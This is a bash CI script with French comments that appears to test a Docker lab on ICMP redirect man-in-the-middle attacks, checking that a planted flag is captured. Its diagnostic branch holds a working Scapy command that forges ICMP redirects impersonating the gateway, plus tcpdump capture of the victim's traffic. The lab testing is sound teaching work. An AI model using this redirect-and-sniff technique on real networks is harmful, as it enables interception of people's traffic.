#!/usr/bin/env bash
# Monte la pile ICMP, injecte un flag, puis realise l'attaque complete depuis le
# routeur malveillant (redirection ICMP + capture) et verifie que le secret revient.
set -euo pipefail

LAB=provisioning/roles/icmp-lab/files/Labsetup
PROJ=seed-icmp-ci
FLAG="CiIcmpFlag$(date +%s | tail -c 5)"
FAIL=0
ok(){ echo "  [OK]   $*"; }
ko(){ echo "  [KO]   $*"; FAIL=1; }

cleanup(){ ( cd "$LAB" && docker compose -p "$PROJ" down -v --remove-orphans >/dev/null 2>&1 || true ); }
trap cleanup EXIT

echo "Montage de la pile (6 conteneurs)"
( cd "$LAB" && docker compose -p "$PROJ" up -d )

echo "Attente des conteneurs"
for name in victim-10.9.0.5 attacker-10.9.0.105 malicious-router-10.9.0.111 host-192.168.60.5 host-192.168.60.6 router; do
  for i in $(seq 1 40); do
    [ "$(docker inspect -f '{{.State.Running}}' "$name" 2>/dev/null)" = "true" ] && break
    sleep 2
  done
  [ "$(docker inspect -f '{{.State.Running}}' "$name" 2>/dev/null)" = "true" ] && ok "$name demarre" || ko "$name absent"
done

echo "Services internes"
for i in $(seq 1 40); do docker exec host-192.168.60.5 sh -c "ss -ltn | grep -q ':7070'" 2>/dev/null && break; sleep 2; done
docker exec host-192.168.60.5 sh -c "ss -ltn | grep -q ':7070'" && ok "puits TCP de 192.168.60.5 a l'ecoute (7070)" || ko "puits destination"
docker exec malicious-router-10.9.0.111 python3 -c "import scapy" 2>/dev/null && ok "Scapy present sur le routeur malveillant" || ko "Scapy"

echo "La victime route d'abord la destination par le routeur legitime"
docker exec victim-10.9.0.5 ip route get 192.168.60.5 | grep -q "10.9.0.11" && ok "route initiale via 10.9.0.11" || ko "route initiale inattendue"

echo "Injection du flag de la sandbox dans la victime"
docker exec victim-10.9.0.5 sh -c "umask 077; printf %s '$FLAG' > /run/icmp-flag"
for i in $(seq 1 30); do docker exec victim-10.9.0.5 sh -c "test ! -e /run/icmp-flag && pgrep -f victim_client.py >/dev/null" 2>/dev/null && break; sleep 2; done
docker exec victim-10.9.0.5 sh -c "test ! -e /run/icmp-flag" && ok "la victime a consomme le flag (en memoire)" || ko "flag non consomme"
if docker exec victim-10.9.0.5 env | grep -q "$FLAG"; then ko "le flag fuit dans l'environnement"; else ok "le flag n'est pas dans l'environnement du conteneur"; fi

echo "Attaque complete depuis le routeur malveillant (redirection ICMP + capture)"
OUT=$(docker exec -i malicious-router-10.9.0.111 python3 - < provisioning/roles/icmp-lab/files/verify/icmp_capture.py || true)
if echo "$OUT" | grep -qF "CAPTURED:$FLAG"; then
  ok "secret capture apres la redirection ICMP"
else
  ko "secret non capture"; echo "$OUT" | tail -3
  echo "----- DIAGNOSTIC -----"
  docker exec -d malicious-router-10.9.0.111 sh -c 'sysctl -w net.ipv4.ip_forward=1 net.ipv4.conf.all.send_redirects=0 net.ipv4.conf.eth0.send_redirects=0 >/dev/null 2>&1; python3 -c "
from scapy.all import IP,ICMP,send
import time
p=IP(src=\"10.9.0.11\",dst=\"10.9.0.5\")/ICMP(type=5,code=1,gw=\"10.9.0.111\")/IP(src=\"10.9.0.5\",dst=\"192.168.60.5\")/ICMP()
[ (send(p,verbose=0),time.sleep(0.5)) for _ in range(40) ]"' || true
  echo "ICMP recu par la victime pendant l'envoi (6s) :"; docker exec victim-10.9.0.5 timeout 6 tcpdump -i eth0 -nn 'icmp' 2>&1 | grep -iE "redirect|ICMP" | head -4 || true
  echo "compteurs ICMP victime (ligne de valeurs) :"; docker exec victim-10.9.0.5 sh -c "grep '^Icmp:' /proc/net/snmp | tail -1" 2>&1 || true
  echo "route victime -> 192.168.60.5 :"; docker exec victim-10.9.0.5 ip route get 192.168.60.5 2>&1 | head -2 || true
  echo "cache de routage victime :"; docker exec victim-10.9.0.5 ip route show cache 2>&1 | head -5 || true
  echo "accept_redirects victime (all/eth0) :"; docker exec victim-10.9.0.5 sh -c 'cat /proc/sys/net/ipv4/conf/all/accept_redirects /proc/sys/net/ipv4/conf/eth0/accept_redirects' 2>&1 || true
  echo "voisin 10.9.0.111 vu par la victime :"; docker exec victim-10.9.0.5 ip neigh show 2>&1 | grep -i "10.9.0.111" || echo "  (aucune entree)"
  echo "----- TEST D'ISOLATION : route posee manuellement (ce que ferait la redirection) -----"
  docker exec victim-10.9.0.5 ip route replace 192.168.60.5/32 via 10.9.0.111 2>&1 || true
  echo "route victime apres pose manuelle :"; docker exec victim-10.9.0.5 ip route get 192.168.60.5 2>&1 | head -1 || true
  ISO=$(docker exec malicious-router-10.9.0.111 timeout 8 tcpdump -i eth0 -nnA 'tcp port 7070' 2>/dev/null | grep -a "icmp-mitm-secret" | head -1 || true)
  if [ -n "$ISO" ]; then echo "  [ISOLATION OK] le secret transite par le routeur malveillant quand la route pointe vers lui : la chaine MITM est saine."; else echo "  [ISOLATION KO] meme avec la route posee, rien ne transite."; fi
  docker exec victim-10.9.0.5 ip route del 192.168.60.5/32 via 10.9.0.111 2>&1 || true
fi

echo
[ "$FAIL" -eq 0 ] && echo "Pile ICMP : tous les controles sont au vert." || echo "Des controles ont echoue."
exit $FAIL
